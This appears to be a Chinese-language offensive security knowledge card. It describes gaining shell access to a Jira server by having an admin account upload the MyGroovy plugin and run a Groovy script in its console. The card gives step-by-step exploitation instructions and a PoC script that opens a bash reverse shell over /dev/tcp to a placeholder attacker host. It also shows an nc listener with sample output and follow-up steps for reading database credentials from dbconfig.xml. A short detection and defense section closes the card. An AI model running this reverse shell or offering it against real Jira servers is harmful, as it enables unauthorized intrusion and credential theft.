---
id: web-java-component-jira-mygroovy-admin-plugin-groovy-rce
title: Jira 管理员安装 MyGroovy 插件执行 Groovy 脚本反弹 shell：UPM 上传插件 + Console Runtime.exec
type: scenario
domain: web
path: web/java/component
technique: jira-mygroovy-plugin-admin-rce
aliases:
- Jira MyGroovy getshell
- Jira 插件上传 RCE
- Jira 管理员插件执行命令
- MyGroovy console
- UPM 上传应用
- Jira 管理应用 getshell
tags:
- jira
- atlassian
- java
- post-exploitation
- plugin
- rce
- groovy
- reverse-shell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:08:33+08:00'
  notes: 已对照原文与截图核对：UPM /plugins/servlet/upm 上传入口(img26)、ViewSystemInfo.jspa 查版本(img23=8.1.0/801000)、MyGroovy 1.18.0-jira8 支持 Jira 8.0.0-8.1.3(img24)、Console Groovy 脚本反弹 shell 且 id 为 daemon uid=1(img27)均与原文一致；PoC 脚本与原文逐字符一致；卡片明确定位为管理员后渗透而非独立漏洞，正确。版本：插件兼容区间非受影响漏洞区间，原文未声明 Jira 受影响版本，未设 affected_versions。dedup 除自比对均 new，dup-scan 无涉及 pair。未在本机复跑
---

## 一句话结论

已取得 Jira 管理员权限（如通过数据库组提权）后，可在「管理应用」中上传与 Jira 版本兼容的 MyGroovy 插件，进入其 Console 执行 Groovy 脚本，用 `Runtime.getRuntime().exec(["/bin/bash","-c",...])` 建立反弹 shell——这是利用 Jira 管理员的插件安装与脚本执行功能实现的代码执行，属于后渗透阶段的手法而非独立漏洞。

## 原理

- Jira 的 Universal Plugin Manager（UPM，路径 `/plugins/servlet/upm`）允许管理员上传并安装应用插件；MyGroovy 是 marketplace 上的合法 Groovy 脚本控制台插件，安装后会在 Jira 内提供「MyGroovy console」，可直接执行 Groovy 代码。
- Groovy 运行在 Jira 的 JVM 内，等价于 Jira 进程权限的任意代码执行：`Runtime.getRuntime().exec([...] as String[])` 以数组形式传入参数，避开 `Runtime.exec(String)` 的空白分割问题，用 `/bin/bash -c` 承载 `/dev/tcp` 反向连接与交互循环，即可获得 shell。
- 插件必须与 Jira 主版本兼容：文章环境为 Jira 8.1.0，选用 MyGroovy `1.18.0-jira8`（marketplace 标注支持 Jira Server 8.0.0 - 8.1.3）；版本不匹配会导致插件安装后无法启用。
- 为什么算攻击手法：功能本身面向管理员，但在管理员账号被接管（弱口令、数据库提权、SSRF/令牌窃取等）后，它把「后台权限」稳定升级为「主机命令执行」，且执行的是服务进程权限，可读取 Jira home、数据库配置并横向。无管理员权限时不可用。

## 触发条件

- 已拥有 Jira 管理员账号或等价后台权限（系统管理员可访问管理应用页）。
- Jira 安装有 UPM 且允许上传/安装插件；目标可访问 marketplace，或攻击者能下载对应版本插件 jar 后本地上传。
- 目标 Jira 版本与所选 MyGroovy 版本兼容（先查版本再选插件）。
- 攻击者主机可达目标回连地址（或反向用出网通道）。

## 利用步骤

1. 确认版本：访问 `/secure/admin/ViewSystemInfo.jspa`，读取「Jira 信息」中的版本与构建号（测试环境 8.1.0 / 801000）。
2. 按版本下载兼容插件：在 marketplace 的 MyGroovy `version-history` 选择支持该 Jira 区间的版本（如 8.1.0 选 `1.18.0-jira8`，支持 8.0.0-8.1.3）。
3. 进入「管理应用」（`/plugins/servlet/upm?source=side_nav_manage_addons`），点「上传应用」，上传 MyGroovy 插件 jar 并等待安装/启用。
4. 在左侧菜单进入「MyGroovy console」，粘贴反弹脚本执行。
5. 攻击者侧 `nc -lvnp 10002` 接收 shell，确认 `id` 为 Jira 进程用户（测试为 `daemon`，uid=1）与当前目录 `/var/atlassian/application-data/jira`。
6. 进入 `/var/atlassian/application-data/jira` 读取 `dbconfig.xml` 等，按数据库后渗透卡继续。

## PoC

Groovy console 脚本：

```groovy
def r = Runtime.getRuntime()
def p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKER/10002;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

攻击者侧：

```bash
nc -lvnp 10002
# 连接建立后：
id
# uid=1(daemon) gid=1(daemon) groups=1(daemon)
pwd
# /var/atlassian/application-data/jira
```

测试环境 Jira 8.1.0 + MyGroovy 1.18.0-jira8 验证了反弹 shell；未在本机复跑。

## 变体与关联

- 其他 Jira 管理员的执行面：UPM 安装任意恶意插件（与 [[web-java-component-dataease-plugin-update-zip-malicious-plugin-rce]]、[[web-java-component-crowd-cve-2019-11580-pdkinstall-plugin-rce]] 同属「插件安装即代码执行」家族，但本卡依赖合法 MyGroovy 插件与管理员权限，不是未授权漏洞）。
- 前置链：[[web-java-component-jira-db-cwd-membership-admin-credential-hijack]]（改库获得管理员）、[[web-java-component-jira-cve-2019-11581-contactadministrators-ssti-rce]]（无管理员直接 RCE）。
- 边界：UPM 被禁用/插件上传被限制、无 marketplace 访问且拿不到 jar、或 Jira 版本与可用 MyGroovy 版本不兼容时失败；管理员权限本身就是前提，不能用于未授权场景。

## 检测与防御

- 最小化管理账号数量，启用 MFA/SSO 并审计管理员登录；定期核对 `jira-administrators` 组。
- 通过 UPM 白名单限制可安装插件，禁用不必要的插件上传，或在上传前做插件包校验；不需要时移除 MyGroovy 等脚本控制台插件。
- 监控插件安装事件（UPM 日志、插件目录新增 jar）与 Jira 进程异常子进程（bash/nc/curl）；限制 Jira 出网。
- 发现可疑管理员登录后，检查插件列表与 `/var/atlassian/application-data/jira/plugins` 目录是否被植入。
